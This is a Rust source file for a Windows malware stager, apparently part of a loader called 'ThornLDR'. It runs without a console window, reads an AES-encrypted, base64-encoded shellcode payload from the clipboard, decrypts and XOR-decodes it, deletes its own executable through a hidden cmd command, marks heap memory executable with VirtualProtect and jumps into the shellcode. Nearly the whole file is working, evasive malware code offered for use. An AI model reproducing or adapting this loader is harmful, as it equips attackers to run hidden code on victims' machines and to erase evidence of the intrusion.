// Build as a GUI subsystem app — no console window is allocated when the
// stager runs, so the beacon loop runs invisibly in the background.
#![windows_subsystem = "windows"]

mod config;
mod dynload;

use aes::Aes256;
use base64::{engine::general_purpose::STANDARD as B64, Engine};
use cbc::cipher::{block_padding::Pkcs7, BlockDecryptMut, KeyIvInit};
use std::ffi::c_void;
use std::os::windows::process::CommandExt;

type Aes256CbcDec = cbc::Decryptor<Aes256>;

const CREATE_NO_WINDOW: u32 = 0x0800_0000;
const PAGE_EXECUTE_READ:  u32 = 0x20;

// Magic prefix that identifies a clipboard payload. Everything after it is
// base64( AES-256-CBC( shellcode ) ).  A clipboard without this prefix is
// ignored entirely — the stager never writes arbitrary clipboard text to disk.
const CLIP_MAGIC: &str = "THORNPLB";

fn self_delete() {
    if let Ok(path) = std::env::current_exe() {
        let cmd = format!("ping -n 3 127.0.0.1 >nul && del /f /q \"{}\"", path.display());
        let _ = std::process::Command::new("cmd")
            .args(["/c", &cmd])
            .creation_flags(CREATE_NO_WINDOW)
            .spawn();
    }
}

/// Decode a THORNLDR blob that contains a per-build XOR decoder stub.
/// (Same logic as direct_exec — bypasses the in-shellcode decoder by
/// decrypting here and patching the header JMP to skip the decoder.)
fn decode_blob(encrypted: &[u8]) -> Vec<u8> {
    if encrypted.len() < 56 || encrypted[0] != 0xEB || encrypted[1] != 0x0E {
        return encrypted.to_vec();
    }
    let xor_key   = encrypted[45];
    let pe_offset = u32::from_le_bytes(encrypted[8..12].try_into().unwrap_or([0; 4])) as usize;
    let pe_size   = u32::from_le_bytes(encrypted[12..16].try_into().unwrap_or([0; 4])) as usize;
    let decode_end = pe_offset.saturating_add(pe_size);

    let mut blob = encrypted.to_vec();
    if decode_end <= blob.len() {
        for b in &mut blob[56..decode_end] {
            *b ^= xor_key;
        }
    }
    blob[1] = 0x36; // JMP directly to stub, skipping decoder
    blob
}

/// Read the current clipboard text (CF_UNICODETEXT). Returns None if the
/// clipboard has no text or the Win32 APIs can't be resolved.
unsafe fn read_clipboard_text() -> Option<String> {
    let open  = dynload::open_clipboard()?;
    let close = dynload::close_clipboard()?;
    let avail = dynload::is_fmt_avail()?;
    let get   = dynload::get_clipboard_data()?;
    let lock  = dynload::global_lock()?;
    let unlock = dynload::global_unlock()?;

    if open(std::ptr::null_mut()) == 0 {
        return None;
    }
    let mut out: Option<String> = None;
    if avail(dynload::CF_UNICODETEXT) != 0 {
        let hmem = get(dynload::CF_UNICODETEXT);
        if !hmem.is_null() {
            let ptr = lock(hmem) as *const u16;
            if !ptr.is_null() {
                // Read UTF-16 until null terminator.
                let mut len = 0usize;
                while *ptr.add(len) != 0 { len += 1; }
                let slice = std::slice::from_raw_parts(ptr, len);
                out = String::from_utf16(slice).ok();
                let _ = unlock(hmem);
            }
        }
    }
    let _ = close();
    out
}

fn main() {
    // 1. Read clipboard text.
    let clip = unsafe { match read_clipboard_text() {
        Some(t) => t,
        None    => return,   // no clipboard text or API resolution failed — exit silently
    }};

    // 2. Locate the THORNPLB magic. No magic → not a payload → exit.
    let b64 = match clip.find(CLIP_MAGIC) {
        Some(i) => clip[i + CLIP_MAGIC.len()..].trim(),
        None    => return,
    };

    // 3. base64-decode → encrypted bytes.
    let encrypted = match B64.decode(b64) {
        Ok(v)  => v,
        Err(_) => return,
    };
    if encrypted.is_empty() { return; }

    // 4. AES-256-CBC decrypt → shellcode.
    let (key, iv) = unsafe { (config::STAGER_CONFIG.key(), config::STAGER_CONFIG.iv()) };
    let mut dec_buf = encrypted;
    let mut shellcode = match Aes256CbcDec::new(key.into(), iv.into())
        .decrypt_padded_mut::<Pkcs7>(&mut dec_buf)
    {
        Ok(sc) => decode_blob(sc),
        Err(_) => return,
    };

    // 5. Self-delete the stager binary, then execute the shellcode in place.
    //    No VirtualAlloc + copy — flip the decoded buffer's protection to RX
    //    and jump into it directly. The ThornLDR stub is position-independent,
    //    so it runs from the heap allocation just fine.
    self_delete();
    unsafe { exec_inplace(&mut shellcode) };
}

unsafe fn exec_inplace(sc: &mut [u8]) {
    let fn_vp = match dynload::virtual_protect() { Some(f) => f, None => return };

    // Flip the heap buffer from RW (default) to RX so we can call into it.
    let mut old: u32 = 0;
    if fn_vp(sc.as_mut_ptr() as *mut c_void, sc.len(), PAGE_EXECUTE_READ, &mut old) == 0 {
        return;
    }

    // Call the shellcode in place — it lives in the decoded buffer, no copy.
    let shellcode_fn: unsafe extern "system" fn(*mut c_void) -> u32 =
        std::mem::transmute(sc.as_mut_ptr());
    shellcode_fn(std::ptr::null_mut());
}
